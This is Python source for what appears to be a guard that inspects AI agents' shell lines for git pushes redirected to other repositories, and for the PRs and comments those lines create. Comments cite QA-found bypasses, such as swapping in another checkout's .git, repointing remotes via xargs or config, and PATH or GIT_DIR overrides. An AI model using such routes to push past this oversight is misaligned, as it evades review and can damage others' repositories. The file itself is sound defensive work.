    """The remotes a line adds or points elsewhere in its own folder (`git remote add <name>
    <url>`, `git remote set-url [--push] <name> <url>`, `git config` of a remote's URL or push
    URL in any scope, `gh repo create <owner/repo> --source . --remote <name>`): by name, how
    ("add": only where there is none of that name yet; "url"; "pushurl"; "?": changed in a way
    not read here, several URLs) and the URL ("" for none read). "*" for every remote: a URL's
    rewrite (`insteadOf`, `pushInsteadOf`), a key the floor can't read, or any change of a
    remote in a line that may work elsewhere (`cd`, `-C`, `--git-dir`, GIT_DIR): its pushes
    can't be told where they go (0.1.73 RC5, QA's RC5-3: `git config remote.origin.url <other>
    && git push origin main` was read as the folder's own). A line that may work elsewhere and
    changes no remote: its pushes are judged as the folder's configuration has them."""
    moves = LINE_MOVES.search(command) or LINE_MOVES.search(squashed(command))
    try:
        commands = line_commands(command)
    except TooComplexError:
        return {"*": ("?", "")} if REMOTE_CHANGES.search(command) else {}
    if repoint_unread(command, commands, cwd):
        return {"*": ("?", "")}
    added: dict[str, tuple[str, str]] = {}

    def put(name: str, how: str, url: str):
        known = added.get(name)
        added[name] = (how, url) if known is None or known == (how, url) else ("?", "")

    for _, rest in commands:
        if not rest:
            continue
        program = program_of(rest[0])
        if program == "git":
            given = git_subcommand(list(rest[1:]))
            if given[:1] == ["config"]:
                for name, how, url in config_repoints(given[1:]):
                    put(name, how, url)
                continue
            if given[:1] != ["remote"] or len(given) < 2:
                continue
            named = option_free(given[2:], {"-t", "-m", "--track", "--master"})
            if given[1] in {"add", "set-url"} and len(named) >= 2 and "--delete" not in given:
                how = "add" if given[1] == "add" else "pushurl" if "--push" in given else "url"
                put(named[0], "?" if "--add" in given[2:] else how, named[1])
            for name in named[:2] if given[1] not in {"add", "set-url"} else ():
                put(name, "?", "")  # (Renamed, removed: not read here.)
        elif program == "gh":
            path, after = gh_path(list(rest[1:]))
            words = [*leading_options(list(rest[1 : len(rest) - len(after)])), *after]
            source = remote = ""
            for at, word in enumerate(words):
                name, given_value, value = word.partition("=")
                value = value if given_value else (words[at + 1] if at + 1 < len(words) else "")
                if name in {"-s", "--source"}:
                    source = value
                elif name in {"-r", "--remote"}:
                    remote = value
            if path[:2] in (["repo", "create"], ["repo", "new"]) and source:
                named = option_free(words, REPO_CREATE_VALUED)
                repo = github_name(named[0]) if named and "/" in named[0] else ""
                if source.rstrip("/") not in {".", "./"}:
                    repo = ""  # (Another folder's remote.)
                put(remote or "origin", "add", f"https://github.com/{repo}.git" if repo else "")
    if added and ((moves and not moves_first(command)) or "*" in added):
        return {"*": ("?", "")}  # (Where it changes them, and what for, isn't told here.)
    if added and inits_here(commands):
        added[FRESH if chained_to_push(command) else FRESH_MAYBE] = ("init", "")
    return added


def chained_to_push(command: str) -> bool:
    """Whether each command of a line up to its last push is joined to the one before by `&&`,
    so runs only where all before it did: a `cd` that fails, or a `git init` that can't write,
    stops the line (0.1.76 RC2's QA, H-P2-1: after `;`, a newline, `||` or `&`, the rest runs in
    the folder the line was in, a checkout of the owner's, its push to their origin)."""
    parsed = shell_commands(command)
    if parsed is None:
        return False
    commands = parsed[0]
    pushes = [
        at
        for at, (_, words) in enumerate(commands)
        if (rest := unwrapped(list(words))[0] if words else [])
        and program_of(rest[0]) == "git"
        and git_command_given(rest)[0] in {"push", "send-pack"}
    ]
    return bool(pushes) and all(joiner == "&&" for joiner, _ in commands[1 : pushes[-1] + 1])


# A line's plain `git init` in the folder its pushes run in (line_remotes): in a folder with no
# `.git` of its own, inside another repository, it makes a new one, with none of that one's
# remotes (push_repo; 0.1.76 RC2: `cd new && git init && git remote add origin <another's> && git
# push origin main` in the task's own checkout was read as a push to its origin).
FRESH = "\x00init"
# The same where a step up to the push isn't joined by `&&` (H-P2-1): the `git init` may fail, the
# rest running in the repository around the folder, or make the new one; read as either.
FRESH_MAYBE = "\x00init?"


def inits_here(commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]]) -> bool:
    """Whether a line runs a plain `git init` in its own folder (no other folder named)."""
    for _, rest in commands:
        if not rest or program_of(rest[0]) != "git":
            continue
        sub, given, own = git_command_given(rest)
        if sub != "init" or given or not init_plain(own):
            continue
        named, at = [], 0
        while at < len(own):
            if own[at] in INIT_VALUED:
                at += 2
                continue
            named += [] if own[at].startswith("-") else [own[at]]
            at += 1
        if set(named) <= {".", "./"}:
            return True
    return False


# What moves a line's git but a `cd` or `pushd` of its own (moves_first), and what groups its
# commands otherwise than one after another (a subshell, braces, a pipe, `||`, a substitution).
OTHER_MOVES = re.compile(
    r"\bpopd\b|\bGIT_DIR\b|\bGIT_WORK_TREE\b|\s-C\b|--git-dir|--work-tree", re.IGNORECASE
)
GROUPED = re.compile(r"[(){}|`]")


def moves_first(command: str) -> bool:
    """Whether a line's only moves are `cd`s or `pushd`s of their own, all before its first git
    or gh, each step up to its push joined by `&&` (chained_to_push): its git works in one
    folder, where the remotes it adds are those its pushes find (line_remotes; 0.1.76, the
    Copilot lane's `cd new && git init … && git remote add origin … && git push -u origin
    main`). What else runs before a push is M1's (repoints_before_push)."""
    unquoted = squashed(command)
    if any(OTHER_MOVES.search(text) or GROUPED.search(text) for text in (command, unquoted)):
        return False
    parsed = shell_commands(command)
    if parsed is None or parsed[1] or not chained_to_push(command):
        return False
    worked = False  # (Whether git or gh ran before.)
    for _, words in parsed[0]:
        rest = unwrapped(list(words))[0] if words else []
        program = program_of(rest[0]) if rest else ""
        if program in {"cd", "pushd"}:
            if worked:
                return False
        elif any(LINE_MOVES.search(word) for word in words):
            return False  # (A move it doesn't follow: `builtin cd`, `sh -c 'cd …'`.)
        worked = worked or program in {"git", "gh"}
    return True


# A line that may point a remote elsewhere in a way the floor doesn't read (0.1.73 RC6, QA's
# RC6-2: `echo <url> | xargs git config remote.origin.url; git push origin main` was read as a
# read of the setting, the push as the folder's own): `config` with a key of a remote's URL or a
# URL's rewrite anywhere in it (REPOINT_WORDS), or git's `config` or `remote` with a route that
# gives a command words the floor doesn't read (REPOINT_ROUTES: xargs, find -exec, parallel, a
# shell's `-c`, eval, env -S; or a function or an alias it defines). Its pushes to a default
# branch and force pushes wait for one OK (line_remotes: every remote's target unknown).
REPOINT_WORDS = re.compile(r"\bconfig\b", re.IGNORECASE)
REPOINT_KEYS = re.compile(r"remote\.|url\.|pushurl|insteadof", re.IGNORECASE)
REPOINT_GIT = re.compile(r"\b(?:config|remote)\b", re.IGNORECASE)
FIND_EXECS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
DEFINES_FUNCTION = re.compile(r"\(\s*\)")
# A line that replaces, moves, copies or links a repository's .git (0.1.75, QA's RC1-2 of 0.1.74:
# `rm -rf .git && cp -r ../prod/.git . && git push origin main` made origin acme/prod, its main
# HEAD), naming a .git to another program than git and these that only read it; or that points
# git at another (`--git-dir` before git's command, GIT_DIR set): where its pushes go isn't the
# folder's configuration's.
GIT_FOLDER_WORD = re.compile(r"(?:^|/)\.git(?:/|$)")
GIT_FOLDER_READS = frozenset(
    "cat ls head tail less more grep egrep fgrep rg stat file wc du tree diff cmp echo printf "
    "test [ readlink realpath basename dirname".split()
)
GIT_GLOBAL_VALUED = frozenset({"-C", "-c", "--git-dir", "--work-tree", "--namespace"})
SETS_NAMES = frozenset({"export", "declare", "typeset", "local", "readonly"})
# And a directory tree copied, synced or extracted, which a .git may come with unnamed (0.1.75:
# `cp -a ../prod/. . && git push origin main`, `rsync -a ../prod/ .`): cp's (scp's) recursive
# copies; rsync, ditto, cpio, pax and unzip, whatever their options; a tar that extracts. A
# file copied (`cp a.txt b.txt`), an archive made: not.
TREE_COPIERS = frozenset({"rsync", "ditto", "cpio", "pax", "unzip"})
RECURSIVE_COPIERS = frozenset({"cp", "gcp", "scp"})
TARS = frozenset({"tar", "gtar", "bsdtar"})


def tree_copied(name: str, arguments: Sequence[str]) -> bool:
    """Whether a command (its program, its arguments) may copy a directory tree into a folder:
    TREE_COPIERS, RECURSIVE_COPIERS with `-r`, `-R` or `-a` (or `--recursive`, `--archive`), TARS
    extracting (`x` in its first word or a cluster of letters, `--extract`, `--get`); find's
    `-exec` and `-execdir` commands read so too."""
    if name in TREE_COPIERS:
        return True
    if name in RECURSIVE_COPIERS:
        for word in arguments:
            if word == "--":
                break
            if word.startswith(("--recursive", "--archive")) or (
                word[:1] == "-" and word[1:2] != "-" and not set(word[1:]).isdisjoint("rRa")
            ):
                return True
        return False
    if name in TARS:
        first = arguments[0] if arguments else ""
        return (first[:1] != "-" and "x" in first) or any(
            word.startswith(("--extr", "--get"))
            or (word[:1] == "-" and word[1:2] != "-" and "x" in word)
            for word in arguments
        )
    if name == "find":
        at = 0
        while at < len(arguments):
            if arguments[at] in FIND_EXECS and at + 1 < len(arguments):
                end = next(
                    (i for i in range(at + 1, len(arguments)) if arguments[i] in {";", "+"}),
                    len(arguments),
                )
                run = arguments[at + 1 : end]
                if run and tree_copied(program_of(run[0]), run[1:]):
                    return True
                at = end
            at += 1
    return False


def git_folder_elsewhere(words: tuple[str, ...], rest: tuple[str, ...]) -> bool:
    """Whether a command replaces, moves, copies or links a .git (GIT_FOLDER_WORD), copies a
    directory tree a .git may come with (tree_copied), or points git at another repository's
    (`git --git-dir …`, GIT_DIR set or exported)."""
    name = program_of(rest[0]) if rest else ""
    if (
        name
        and name != "git"
        and name not in GIT_FOLDER_READS
        and any(GIT_FOLDER_WORD.search(word) for word in rest[1:])
    ):
        return True
    if name in SWAPPERS and spelled_git(name, [w for w in rest[1:] if w[:1] != "-"]):
        return True  # (QA's F2 on 2c2d8297: `.[g]it`, `.g?t`, `.gi{t,}`, `$g`.)
    if tree_copied(name, rest[1:]):
        return True  # (A .git may come with a folder copied over: `cp -a ../prod/. .`.)
    if any(
        word.startswith("GIT_DIR=")
        or (word == "GIT_DIR" and bool(words) and words[0] in SETS_NAMES)
        for word in words
    ):
        return True
    if name == "git":
        at = 1
        while at < len(rest) and rest[at].startswith("-"):
            if rest[at] == "--git-dir" or rest[at].startswith("--git-dir="):
                return True
            at += 2 if rest[at] in GIT_GLOBAL_VALUED else 1
    return False


# Whether repoint_unread reads M1's rule (repoints_before_push): floor_git reads a line it holds
# again without it, to tell a push held only for what runs before it (PUSH_REPOINTED).
WRITES_READ: contextvars.ContextVar[bool] = contextvars.ContextVar("WRITES_READ", default=True)
# 0.1.75 (QA's M1 on 3ec680a8) held a push to a default branch, or a force push, in a line where
# any command before it could write files (a .git replaced by a pattern, a gitfile, an inline
# program, an archive). 0.1.77 (the owner's call: many checks add friction; the floor reads
# command lines, not what their programs write, as with a script): such a push, free alone, runs
# after a test, a build, an edit or a copy too. It waits for one OK only where the line's own words
# may point git elsewhere first: an assignment of PATH, HOME, XDG_… or GIT_… (by `export` and the
# like too; a GIT_… prefix, or a word made as it runs, on the push itself), git's path set by hand
# (`hash -p`), a command whose name the line makes up, git beyond its ordinary work (GIT_WORK, a
# plain init among it: a clone, `update-ref`, `symbolic-ref`…), an upstream set, a rebase that
# runs commands (repoints_before_push). A remote's or its URL's change is read where it points
# (line_remotes) or waits (REPOINT_WORDS); a .git named, or a tree copied over the checkout, waits
# (git_folder_elsewhere); git's configuration written to its files, too (Writes).
GIT_WORK = frozenset(
    "add commit status log diff show fetch pull checkout switch restore reset rm mv stash tag "
    "rev-parse describe merge rebase cherry-pick ls-files branch push remote config init "
    # (Reads, and work on the checkout, its index and objects that moves no ref by hand.)
    "grep blame shortlog ls-remote for-each-ref rev-list merge-base show-ref ls-tree cat-file "
    "count-objects var check-ignore check-attr name-rev show-branch range-diff whatchanged "
    "verify-commit verify-tag cherry version help reflog revert apply am format-patch archive "
    "clean gc notes submodule sparse-checkout".split()
)
# A plain `git init`'s options (0.1.75 RC1's QA, RC1-1: a new repository's first push): not one
# that puts its .git elsewhere (`--separate-git-dir`), copies templates (hooks) into it or makes it
# bare; those with a value, and a folder named (it makes a repository, or reads one again).
INIT_PLAIN = frozenset(
    {"-q", "--quiet", "-b", "--initial-branch", "--object-format", "--ref-format", "--shared"}
)
INIT_VALUED = frozenset({"-b", "--initial-branch", "--object-format", "--ref-format"})
# Options that set where a branch pushes or pulls (another remote's branch, as `git push` with no
# remote named goes): per command, long ones and short letters.
UPSTREAM_SETS = {
    "push": ({"--set-upstream"}, "u"),
    "branch": ({"--set-upstream-to", "--track"}, "ut"),
    "checkout": ({"--track"}, "t"),
    "switch": ({"--track"}, "t"),
    "fetch": ({"--set-upstream"}, ""),
    "pull": ({"--set-upstream"}, ""),
}
GIT_ELSEWHERE_NAMES = re.compile(
    r"(?:PATH|path|fpath|FPATH|HOME|ZDOTDIR|BASH_ENV|ENV|XDG_\w*|GIT_\w*)="
)
# The shell's commands that set variables given as words (`export PATH=…`, `declare -x HOME=…`),
# and those that read a value into one they name (`read -r PATH`, `printf -v PATH …`: I1-1).
SETS_VARIABLES = frozenset({"export", "declare", "typeset", "local", "readonly"})
READS_VARIABLES = frozenset({"read", "mapfile", "readarray", "getopts"})
GIT_ELSEWHERE_NAME = re.compile(GIT_ELSEWHERE_NAMES.pattern.removesuffix("="))


def git_command_given(rest: Sequence[str]) -> tuple[str, list[str], Sequence[str]]:
    """git's command among its words (past its options before it), the options it was given
    (`-c`, `--git-dir`…) and the command's own words."""
    at, given = 1, []
    while at < len(rest) and rest[at].startswith("-"):
        given.append(rest[at].partition("=")[0])
        at += 2 if rest[at] in GIT_GLOBAL_VALUED else 1
    return (rest[at] if at < len(rest) else ""), given, rest[at + 1 :]


def repoints_before_push(command: str) -> bool:
    """Whether a line's own words before its last push may point git elsewhere (M1: see
    GIT_WORK), or the push sets GIT_… or makes up a word itself; fails closed where the line
    doesn't parse."""
    parsed = shell_commands(command, True)
    if parsed is None:
        return True
    commands = [words for _, words in parsed[0]]
    pushes = [
        at
        for at, words in enumerate(commands)
        if (rest := unwrapped(list(words))[0])
        and program_of(rest[0]) == "git"
        and git_command_given(rest)[0] in {"push", "send-pack"}
    ]
    if not pushes:
        return False
    for at, words in enumerate(commands[: pushes[-1] + 1]):
        if not words:
            continue
        name, after = command_name(list(words))
        given = words[: max(after - 1, 0)] if name else words  # (Assignments alone: all of them.)
        if any(GIT_ELSEWHERE_NAMES.match(word) for word in given):
            return True  # (PATH, HOME, GIT_… set: another git, or its configuration elsewhere.)
        if at in pushes:
            if any(MADE_UP in word or GIT_ELSEWHERE_NAMES.match(word) for word in words):
                return True  # (`GIT_COMMON_DIR=… git push`, `env PATH=… git push`, `env -S`.)
            continue
        if name and repoints(unwrapped(list(words))[0]):
            return True
    return False


def repoints(
    rest: Sequence[str],
    names: re.Pattern[str] = GIT_ELSEWHERE_NAMES,
    name_alone: re.Pattern[str] = GIT_ELSEWHERE_NAME,
) -> bool:
    """Whether a command (past env, nice, xargs…) may point a later push elsewhere: one whose
    name the line makes up; the shell's own commands that set PATH, HOME, XDG_… or GIT_…
    (`export`, `declare -x`, `readonly`…: SETS_VARIABLES; a name the line makes up, or a
    reference to another, `-n`, too) or read a value into one (`read`, `printf -v`, `mapfile`:
    READS_VARIABLES), or git's path (`hash -p`); git beyond its ordinary work (GIT_WORK), an
    init that isn't plain, an upstream set (UPSTREAM_SETS) or a rebase that runs commands; find
    running git or a made-up name."""
    rest = list(rest)
    while rest and program_of(rest[0]) == "builtin":
        rest = rest[1:]
    if not rest:
        return False
    if MADE_UP in rest[0]:
        return True
    program = program_of(rest[0])
    if program in SETS_VARIABLES:
        return any(
            names.match(word)
            or UNSETTLED.search(word.partition("=")[0])
            or (word[:1] == "-" and word[1:2] != "-" and "n" in word[1:])
            for word in rest[1:]
        )
    if program in READS_VARIABLES:
        named = [word for word in rest[1:] if word[:1] != "-"]
    elif program == "printf" and rest[1:2] and rest[1].startswith("-v"):
        named = [rest[1][2:] or (rest[2] if len(rest) > 2 else "")]
    else:
        named = []
    if any(name_alone.fullmatch(word) or UNSETTLED.search(word) for word in named):
        return True
    if program == "hash":  # (`hash -p ./g git`: git's path, given.)
        given = any(word[:1] == "-" and "p" in word[1:] for word in rest[1:])
        return given and any(program_of(word) == "git" or MADE_UP in word for word in rest[2:])
    if program == "find":
        return any(
            word in FIND_EXECS
            and at + 1 < len(rest)
            and (MADE_UP in rest[at + 1] or program_of(rest[at + 1]) == "git")
            for at, word in enumerate(rest)
        )
    if program != "git":
        return False
    sub, _, own = git_command_given(rest)
    if sub and sub not in GIT_WORK:
        return True
    if sub == "init":
        return not init_plain(own)
    long, short = UPSTREAM_SETS.get(sub, (set(), ""))
    for word in own:
        if word.partition("=")[0] in long or (
            short and word[:1] == "-" and word[1:2] != "-" and set(word[1:]) & set(short)
        ):
            return True
    return sub == "rebase" and any(w in {"-x", "--exec"} or w.startswith("--exec") for w in own)


def init_plain(words: Sequence[str]) -> bool:
    """Whether `git init`'s own words are a plain one's (INIT_PLAIN)."""
    at = 0
    while at < len(words):
        name, given, _ = words[at].partition("=")
        if name.startswith("-"):
            if name not in INIT_PLAIN:
                return False
            at += 1 if given or name not in INIT_VALUED else 2
        else:
            at += 1
    return True


def repoint_unread(
    command: str, commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], cwd: str = ""
) -> bool:
    """Whether a line may point a remote elsewhere in a way line_remotes doesn't read (RC6-2):
    the words; a .git replaced or another repository's (git_folder_elsewhere, RC1-2); or git's
    `config` or `remote` in a line with a command whose words another program gives git (xargs,
    find -exec, parallel, eval), a script it gives a shell (`sh -c`, env -S, an alias's value),
    or a function it defines."""
    texts = (command, squashed(command))
    if any(REPOINT_WORDS.search(text) and REPOINT_KEYS.search(text) for text in texts):
        return True
    if WRITES_READ.get() and repoints_before_push(command):
        return True  # (M1: git pointed elsewhere first, maybe.)
    commands = list(commands)
    if any(git_folder_elsewhere(words, rest) for words, rest in commands):
        return True  # (RC1-2: a .git replaced, or another repository's.)
    if checkout_swapped(commands, cwd):
        return True  # (QA's F2 on 2c2d8297: the checkout itself moved, linked over.)
    if not any(GIT_WORD.search(text) and REPOINT_GIT.search(text) for text in texts):
        return False
    if any(DEFINES_FUNCTION.search(text) for text in texts):
        return True
    for words, rest in commands:
        name = program_of(rest[0]) if rest else ""
        if words[:1] == ("function",) or name in {"parallel", "eval", "trap"}:
            return True
        if (name == "find" and FIND_EXECS & set(rest)) or inner_scripts(list(words)):
            return True
        if unwrapped(list(words))[1]:
            return True  # (xargs.)
    return False


# git configuration that says where a push goes on GitHub (config_repoints): a remote's URL and
# push URL; a URL's rewrite, which may route any remote elsewhere.
REMOTE_URL_KEY = re.compile(r"remote\.(.+)\.(url|pushurl)", re.IGNORECASE | re.DOTALL)
URL_REWRITE_KEY = re.compile(r"url\..+\.(?:insteadof|pushinsteadof)", re.IGNORECASE | re.DOTALL)
# What may change a remote's URL, as a line too complex to read says it (line_remotes).
REMOTE_CHANGES = re.compile(r"\bremote\b|insteadof|pushurl|\.url\b", re.IGNORECASE)


def config_given(words: list[str]) -> tuple[str, list[str], set[str]]:
    """`git config <words>` read: its command (git 2.46's `get`, `set`…: CONFIG_ACTIONS; "" for
    none), its other words but options and their values, and its options' names."""
    positional, options, at = [], set(), 0
    while at < len(words):
        word = words[at]
        at += 1
        if word.startswith("-") and len(word) > 1:
            name = word.partition("=")[0]
            options.add(name)
            at += name in CONFIG_VALUED and "=" not in word
            continue
        positional.append(word)
    action = positional[0] if positional[:1] and positional[0] in CONFIG_ACTIONS else ""
    return action, positional[1:] if action else positional, options


def config_reads(words: list[str]) -> bool:
    """Whether `git config <words>` only reads (`get`, `list`, CONFIG_READS; a key alone)."""
    action, positional, options = config_given(words)
    if action in {"list", "get"} or options & CONFIG_READS:
        return True
    return not action and not options & CONFIG_CHANGES and len(positional) < 2


def config_repoints(words: list[str]) -> list[tuple[str, str, str]]:
    """What `git config <words>` changes of where pushes go on GitHub (line_remotes), in any
    scope (`--global`, `--file …`) and either syntax (`git config set`): each remote whose URL or
    push URL it sets, with how ("url", "pushurl"; "?" where it adds one, unsets or renames, sets
    one of several, or by a value it can't read) and the URL; "*" for every remote (a URL's
    rewrite, a section of them, an editor, a key it can't read). Reading changes nothing."""
    action, positional, options = config_given(words)
    if action in {"list", "get"} or options & CONFIG_READS:
        return []
    if action == "edit" or options & {"-e", "--edit"}:
        return [("*", "?", "")]
    sections = action.endswith("-section") or bool(
        options & {"--rename-section", "--remove-section"}
    )
    if not action and not options & CONFIG_CHANGES and len(positional) < 2:
        return []  # (`git config NAME`: it reads it.)
    unsets = action == "unset" or bool(options & {"--unset", "--unset-all"})
    several = bool(options & {"--add", "--append", "--value"}) or len(positional) > 2
    found: list[tuple[str, str, str]] = []
    for key in positional[: 2 if sections else 1]:
        if RUNTIME_MADE.search(key):
            return [("*", "?", "")]
        lower = key.lower()
        if sections:
            if lower in {"remote", "url"} or lower.startswith("url."):
                found.append(("*", "?", ""))
            elif lower.startswith("remote."):
                found.append((key[7:], "?", ""))
            continue
        if URL_REWRITE_KEY.fullmatch(lower):
            found.append(("*", "?", ""))
        elif remote := REMOTE_URL_KEY.fullmatch(key):
            value = "" if unsets else (positional[1] if len(positional) > 1 else "")
            plain = bool(value) and not several and not RUNTIME_MADE.search(value)
            found.append((remote[1], remote[2].lower() if plain else "?", value if plain else ""))
    return found


# What a worker's line made on GitHub, by Chief of Staff's record (0.1.73, RC1-1): the PR its task
# opened, which it may merge (TaskActions.record_opened), and the repository it created, its own
# with its main and default branch (record_repo). Taken only from a real `gh pr create` (`gh repo
# create`) the floor's own reader finds, run last on its line, so that the line's status is its
# own, with its output the line's (no `>`, `|`, `&`; its errors may go anywhere); after commands
# joined by `;`, `&&` or a newline that end before it starts (CREATE_BEFORE: none that runs on
# later, as a trap or a background job does, nor one that makes `gh` another program); with
# substitutions in its words that only print (CREATE_PRINTERS). And from the one URL of its kind
# in all the line printed: gh prints its own, so another command's makes two, wherever an agent
# puts what a command said to its errors. An echo, a comment, `||`, a pipe, a command after it,
# a dry run: no record. What an earlier line of its shell left (a function or alias named gh, a
# gh first on PATH) isn't seen here: a repository so recorded is a claim, its own once GitHub
# confirms it was created while that create ran, by an account the worker acts as
# (Events.confirm_claims); a PR, once GitHub says its head is the worker's (head_is_own).
CREATE_BEFORE = frozenset({"cd", "pushd", "popd", "git", "gh", "mkdir", "echo", "printf", "cat",
                           "ls", "pwd", "true", ":"})  # fmt: skip
CREATE_PRINTERS = frozenset({"cat", "echo", "printf", "git", "date", "pwd", "basename",
                             "dirname"})  # fmt: skip
CREATE_SETTINGS = frozenset({"GH_REPO", "GH_PROMPT_DISABLED", "GH_NO_UPDATE_NOTIFIER", "NO_COLOR",
                             "CLICOLOR", "GH_FORCE_TTY", "GH_PAGER", "PAGER"})  # fmt: skip
CREATE_JOINERS = frozenset({"", ";", "&&"})
# `gh pr create`'s options that take a value, long and by letter (its switches: -d, -e, -f, and
# -w and -h, which create nothing).
PR_CREATE_VALUED = (
    frozenset({"--assignee", "--base", "--body", "--body-file", "--head", "--label", "--milestone",
               "--project", "--recover", "--reviewer", "--template", "--title", "--repo"}),
    "aBbFHlmprTtR",
)  # fmt: skip
CREATED_PR_URL = re.compile(
    r"https://github\.com/([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)/pull/([0-9]+)"
)
CREATED_REPO_LINE = re.compile(
    r"(?:\S+\s+)?Created repository ([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+) on (?:GitHub|github\.com)"
    r"|https://github\.com/([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)"
)
TERMINAL_CODES = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")
GITHUB_HOSTS = frozenset({"github.com", "www.github.com"})


def plain_create(command: str, path: tuple[str, ...]) -> tuple[list[str], dict[str, str]] | None:
    """The `gh <path>` (`pr create`, `repo create`; `new` for create; `pr comment`, `api`: a
    comment's post, comment_post_target) a line runs last, as its record takes one (above): its
    words (gh's options before its command too, its redirections out) and the settings it is
    given (`GH_REPO=…`); None for a line that runs no such create so."""
    if len(command) > MOST_LINE or "gh" not in command or not GH_WORD.search(command):
        return None
    try:
        parsed = shell_commands(command, whole=True)
        if parsed is None or not parsed[0] or not all(prints_only(body) for body in parsed[1]):
            return None
    except TooComplexError:
        return None
    commands = parsed[0]
    if not commands[-1][1]:  # (A separator ends the line: `;` or a newline only.)
        if commands[-1][0].strip(";\n") or len(commands) < 2:
            return None
        commands = commands[:-1]
    if any(joiner.replace("\n", "") not in CREATE_JOINERS for joiner, _ in commands):
        return None
    for _, words in commands[:-1]:
        if not words or type(words[0]) is not str or words[0] not in CREATE_BEFORE:
            return None
    last, settings = commands[-1][1], {}
    while last and isinstance(last[0], Assignment):
        key, _, value = last[0].partition("=")
        if key not in CREATE_SETTINGS:
            return None
        settings[key], last = value, last[1:]
    if not last or type(last[0]) is not str or last[0] != "gh":
        return None
    words, target = [], False
    for word in last[1:]:
        if target:
            target = False
            continue
        if not isinstance(word, Redirecting):
            words.append(word)
            continue
        number, operator = word[: word.at], word[word.at :]
        if operator[:1] != "<" and (not number.isdigit() or number == "1"):
            return None  # (Its output elsewhere than the line's: `>`, `1>`, `&>`, `>&2`.)
        target = not operator.strip("<>&|-")
    found, after = gh_path(words)
    if found[: len(path)] != list(path) and (
        path[1:] != ("create",) or found[:2] != [path[0], "new"]
    ):
        return None
    words = [*leading_options(words[: len(words) - len(after)]), *after]
    # Only a create that creates (RC2-4): a dry run prints what it would make, its body too;
    # --web and help make nothing and print no URL of their own, so an earlier command's would
    # be the line's one.
    if flag_on(words, {"--dry-run", "--help", "--web"}):
        return None
    if path == ("pr", "create") and pr_words(words, PR_CREATE_VALUED)[2] & {"w", "h"}:
        return None
    return words, settings


def prints_only(body: str, depth: int = 0) -> bool:
    """Whether what a substitution runs only prints (CREATE_PRINTERS, joined plainly): its words
    are a create's, and nothing of it runs on after the create."""
    if depth > MOST_NESTED:
        return False
    try:
        parsed = shell_commands(body, whole=True)
    except TooComplexError:
        return False
    if parsed is None:
        return False
    for joiner, words in parsed[0]:
        plain = joiner.replace("\n", "")
        if not words:
            if plain.strip(";"):
                return False
            continue
        if plain not in CREATE_JOINERS or type(words[0]) is not str:
            return False
        if words[0] not in CREATE_PRINTERS:
            return False
    return all(prints_only(inner, depth + 1) for inner in parsed[1])


def printed_lines(output: str) -> list[str]:
    """What a command printed, line by line, without the terminal's colours or spaces around."""
    return [line.strip() for line in TERMINAL_CODES.sub("", output or "").splitlines()]


def pr_create_target(command: str) -> str | None:
    """The repository a line's `gh pr create` names, as its record takes one (plain_create):
    "owner/repo" (lowercase) by `-R`/`--repo` or GH_REPO, "" when it names none; None for a line
    that runs no such create, or names one the floor can't read. Read as the line starts, of all
    of it (Events.record_command: a long PR body before the create is kept in part only)."""
    found = plain_create(command, ("pr", "create"))
    if found is None:
        return None
    words, settings = found
    repo, at = settings.get("GH_REPO", ""), 0
    while at < len(words):
        word = words[at]
        at += 1
        if word == "--":
            break
        name, equals, value = word.partition("=")
        if name in {"-R", "--repo"} and not equals:
            value, at = (words[at] if at < len(words) else ""), at + 1
        elif word.startswith("-R") and name != "-R":
            value = word[2:].removeprefix("=")
        elif name != "--repo":
            continue
        repo = value
    return (github_name(repo) or None) if repo else ""


def printed_pr_url(output: str, repo: str = "") -> str | None:
    """The URL of the PR a create opened, by what its line printed: the one PR URL in all of it
    (gh prints its own: another command's would make two), in `repo` when the create names one."""
    printed = [said for line in printed_lines(output) if (said := CREATED_PR_URL.fullmatch(line))]
    if len({(said[1].lower(), said[2].lower(), int(said[3])) for said in printed}) != 1:
        return None
    url = printed[-1]
    if repo and repo != f"{url[1]}/{url[2]}".lower():
        return None
    return f"https://github.com/{url[1]}/{url[2]}/pull/{int(url[3])}"


def created_pr_url(command: str, output: str) -> str | None:
    """The URL of the PR a line's `gh pr create` opened, by its record (pr_create_target,
    printed_pr_url)."""
    repo = pr_create_target(command)
    return None if repo is None else printed_pr_url(output, repo)


def created_pr(command: str, output: str) -> str | None:
    """The PR a line's `gh pr create` opened ("owner/repo#n", lowercase), by its record."""
    url = created_pr_url(command, output)
    found = CREATED_PR_URL.fullmatch(url) if url else None
    return f"{found[1]}/{found[2]}#{found[3]}".lower() if found else None


# A comment a worker's line posts (0.1.81), as its record takes one (its task's own, which it may
# delete at once: OWN_COMMENTS): a `gh pr|issue comment` that posts one, or gh api's POST of one
# (an issue's or a PR's, a review's or a reply to one, a commit's) whose answer is GitHub's as it
# came (only these options: no `--jq`, `--template`, `--include`, `--verbose`, `--cache`, nor
# another host), run last on its line as a create is (plain_create); recorded by what that gh
# printed (printed_comments): its URL, or its answer's id and node, which ends the line's output.
COMMENT_POST_PATHS = (
    (re.compile(r"repos/([^/]+)/([^/]+)/issues/(\d+)/comments"), "issuecomment-"),
    (re.compile(r"repos/([^/]+)/([^/]+)/pulls/(\d+)/comments(?:/\d+/replies)?"), "discussion_r"),
    (re.compile(r"repos/([^/]+)/([^/]+)/commits/[^/]+/comments()"), "commitcomment-"),
)
COMMENT_API_OPTIONS = frozenset({"-X", "--method", "-f", "--raw-field", "-F", "--field", "-H",
                                 "--header", "--input"})  # fmt: skip
COMMENT_POSTED_URL = re.compile(
    r"https://github\.com/([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)/(?:(?:pull|issues)/([0-9]+)"
    r"|commit/[0-9a-fA-F]+)#(issuecomment-|discussion_r|commitcomment-)([0-9]+)"
)
COMMENT_NODE = re.compile(r"[A-Za-z0-9_=-]{1,100}")
# Copilot's own lines after what a command printed (`<exited with exit code 0>`).
AGENT_MARKS = re.compile(r"<(?:command\b|shellId: |exited with\b)[^<>]*>")


def comment_post_target(command: str) -> dict[str, str] | None:
    """The comment a line posts, as its record takes one (above): its anchor ("issuecomment-",
    "discussion_r", "commitcomment-"), its repository ("owner/repo", lowercase; "" when the line
    names none) and its PR's or issue's number ("" when it names none or has none); "api": "1"
